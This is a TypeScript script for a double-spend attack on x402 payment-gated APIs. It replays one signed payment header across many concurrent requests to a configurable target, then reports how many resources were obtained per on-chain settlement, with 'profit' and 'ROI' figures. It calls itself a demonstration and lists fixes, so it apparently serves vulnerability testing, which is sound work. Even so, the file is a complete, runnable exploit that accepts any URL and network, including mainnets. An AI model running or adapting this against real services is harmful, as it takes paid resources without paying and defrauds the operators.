import { createPaymentHeader, selectPaymentRequirements } from "x402/client";
import { decodeXPaymentResponse } from "x402/shared";
import { createSigner, type PaymentRequirements, type Network } from "x402/types";
import type { Hex } from "viem";

const PRIVATE_KEY = process.env.PRIVATE_KEY as Hex | string;
const TARGET_URL = process.env.TARGET_URL || "http://localhost:4021/weather";
const NETWORK = (process.env.NETWORK || "base-sepolia") as Network;
const CONCURRENT_REQUESTS = parseInt(process.env.CONCURRENT_REQUESTS || "10");
const HTTP_METHOD = (process.env.HTTP_METHOD || "GET").toUpperCase();

if (!PRIVATE_KEY) {
  console.error("❌ Error: PRIVATE_KEY environment variable is required");
  process.exit(1);
}

/**
 * Launches a double-spend attack demonstration by sending multiple concurrent requests with the same payment signature
 *
 * @param targetUrl - The target API endpoint URL to attack
 * @param concurrentRequests - Number of concurrent requests to send with the same payment
 * @param network - The blockchain network to use
 * @param httpMethod - HTTP method (GET or POST)
 */
async function launchDoubleSpendAttack(
  targetUrl: string,
  concurrentRequests: number,
  network: Network,
  httpMethod: string,
) {
  console.log(`\n${"═".repeat(70)}`);
  console.log(`   X402 DOUBLE-SPEND ATTACK DEMONSTRATION`);
  console.log(`${"═".repeat(70)}`);

  // Create signer (returns SignerWallet for EVM chains)
  const signer = await createSigner(network, PRIVATE_KEY);
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  const wallet = signer as any; // Type assertion for simplicity since we know it's a SignerWallet

  console.log(`\n📝 Configuration:`);
  console.log(`   Wallet: ${wallet.account.address}`);
  console.log(`   Network: ${network}`);
  console.log(`   HTTP Method: ${httpMethod}`);
  console.log(`   Target: ${targetUrl}`);
  console.log(`   Concurrent Requests: ${concurrentRequests}`);

  console.log(`\n🎯 Step 1: Fetching payment requirements...`);

  // Step 1: Get payment requirements
  const initialResponse = await fetch(targetUrl, {
    method: httpMethod,
    headers: httpMethod === "POST" ? { "Content-Type": "application/json" } : {},
  });

  if (initialResponse.status !== 402) {
    throw new Error(`Expected 402 Payment Required, got ${initialResponse.status}`);
  }

  const paymentData = (await initialResponse.json()) as {
    x402Version: number;
    accepts: PaymentRequirements[];
  };

  const requirement = selectPaymentRequirements(paymentData.accepts, undefined, "exact");

  console.log(`   Required: ${requirement.maxAmountRequired} atomic units`);
  console.log(`   Network: ${requirement.network}`);
  console.log(`   Asset: ${requirement.asset}`);

  // Step 2: Create a SINGLE payment signature
  console.log(`\n🎯 Step 2: Creating payment signature...`);
  const paymentHeader = await createPaymentHeader(signer, paymentData.x402Version, requirement);

  // Decode to get the nonce
  const decodedPayment = JSON.parse(Buffer.from(paymentHeader, "base64").toString("utf-8"));
  const nonce = decodedPayment.payload?.authorization?.nonce || "unknown";
  console.log(`   Nonce: ${nonce.substring(0, 16)}...`);

  // Step 3: Launch concurrent requests with the SAME signature
  console.log(`\n🎯 Step 3: Sending ${concurrentRequests} concurrent requests...`);
  console.log(`   ⚠️  All requests use the SAME payment signature!\n`);

  const startTime = Date.now();

  // Send all requests concurrently
  const promises = Array.from({ length: concurrentRequests }, async (_, i) => {
    const requestId = i + 1;
    const reqStartTime = Date.now();

    try {
      const response = await fetch(targetUrl, {
        method: httpMethod,
        headers: {
          "X-PAYMENT": paymentHeader,
          "Access-Control-Expose-Headers": "X-PAYMENT-RESPONSE",
          ...(httpMethod === "POST" ? { "Content-Type": "application/json" } : {}),
        },
      });

      const responseTime = Date.now() - reqStartTime;
      const success = response.status === 200;

      // Check settlement status
      let settled = false;
      let txHash: string | undefined;
      const paymentResponseHeader = response.headers.get("X-PAYMENT-RESPONSE");
      if (paymentResponseHeader) {
        try {
          const decoded = decodeXPaymentResponse(paymentResponseHeader);
          settled = decoded.success;
          txHash = decoded.transaction;
        } catch {
          // Ignore decode errors
        }
      }

      const statusIcon = success ? "✅" : "❌";
      const settlementInfo = settled ? ` [Settled: ${txHash?.substring(0, 10)}...]` : "";
      console.log(
        `   Request #${requestId}: ${statusIcon} ${response.status} (${responseTime}ms)${settlementInfo}`,
      );

      return {
        requestId,
        success,
        status: response.status,
        responseTime,
        settled,
        txHash,
      };
    } catch {
      const responseTime = Date.now() - reqStartTime;
      console.log(`   Request #${requestId}: ❌ Error (${responseTime}ms)`);
      return {
        requestId,
        success: false,
        status: 0,
        responseTime,
      };
    }
  });

  const results = await Promise.all(promises);
  const totalTime = Date.now() - startTime;

  // Analyze results
  const successCount = results.filter(r => r.success).length;
  const failedCount = results.filter(r => !r.success).length;
  const settledCount = results.filter(r => r.settled).length;

  console.log(`\n${"═".repeat(70)}`);
  console.log(`   ATTACK RESULTS`);
  console.log(`${"═".repeat(70)}\n`);

  console.log(`📊 Summary:`);
  console.log(`   Total Requests:       ${concurrentRequests}`);
  console.log(`   Successful (200 OK):  ${successCount} ✅`);
  console.log(`   Failed:               ${failedCount} ❌`);
  console.log(`   Settled On-Chain:     ${settledCount} 💰`);
  console.log(`   Total Time:           ${totalTime}ms\n`);

  const successRate = (successCount / concurrentRequests) * 100;
  const profitMultiplier = settledCount > 0 ? successCount / settledCount : 0;

  console.log(`📈 Effectiveness:`);
  console.log(`   Success Rate:         ${successRate.toFixed(1)}%`);
  console.log(
    `   Profit Multiplier:    ${profitMultiplier.toFixed(1)}x ${profitMultiplier > 1 ? "💰💰💰" : ""}\n`,
  );

  // Verdict
  console.log(`${"═".repeat(70)}`);
  if (profitMultiplier > 1) {
    console.log(`\n🚨 VULNERABILITY CONFIRMED! 🚨\n`);
    console.log(`   The server is VULNERABLE to double-spend attacks!`);
    console.log(`   ${successCount} resources obtained with only ${settledCount} payment(s).\n`);

    const costPerRequest = parseFloat(requirement.maxAmountRequired) / 1e6;
    const actualCost = costPerRequest * settledCount;
    const resourceValue = costPerRequest * successCount;
    const profit = resourceValue - actualCost;

    console.log(`💰 Economic Analysis:`);
    console.log(`   Actual Cost:          $${actualCost.toFixed(6)} USDC`);
    console.log(`   Resources Value:      $${resourceValue.toFixed(6)} USDC`);
    console.log(`   Net Profit:           $${profit.toFixed(6)} USDC`);
    console.log(`   ROI:                  ${((profit / actualCost) * 100).toFixed(0)}%\n`);

    console.log(`⚠️  Recommendations:`);
    console.log(`   1. Implement Facilitator-level nonce caching`);
    console.log(`   2. Or switch to synchronous settlement mode`);
    console.log(`   3. Add server-side nonce tracking`);
    console.log(`\n   See: docs/2-security-double-spend-analysis.md\n`);
  } else if (successCount > 0) {
    console.log(`\n✅ Server has adequate protection\n`);
    console.log(`   Only ${successCount} of ${concurrentRequests} requests succeeded.`);
    if (settledCount === successCount) {
      console.log(`   All successful requests were properly settled.\n`);
    }
  } else {
    console.log(`\n❌ All requests failed\n`);
    console.log(`   The server may be offline or have strict protection.\n`);
  }

  console.log(`${"═".repeat(70)}\n`);
}

// Main
// Allow command line arguments to override .env values
const targetUrl = process.argv[2] || TARGET_URL;
const concurrentRequests = parseInt(process.argv[3]) || CONCURRENT_REQUESTS;
const network = (process.argv[4] as Network) || NETWORK;

console.log(`\n⚙️  Configuration Source:`);
console.log(`   Target URL: ${process.argv[2] ? "CLI" : ".env"} = ${targetUrl}`);
console.log(`   Concurrent: ${process.argv[3] ? "CLI" : ".env"} = ${concurrentRequests}`);
console.log(`   Network: ${process.argv[4] ? "CLI" : ".env"} = ${network}`);

launchDoubleSpendAttack(targetUrl, concurrentRequests, network, HTTP_METHOD).catch(error => {
  console.error("\n❌ Attack failed:");
  console.error(error);
  process.exit(1);
});
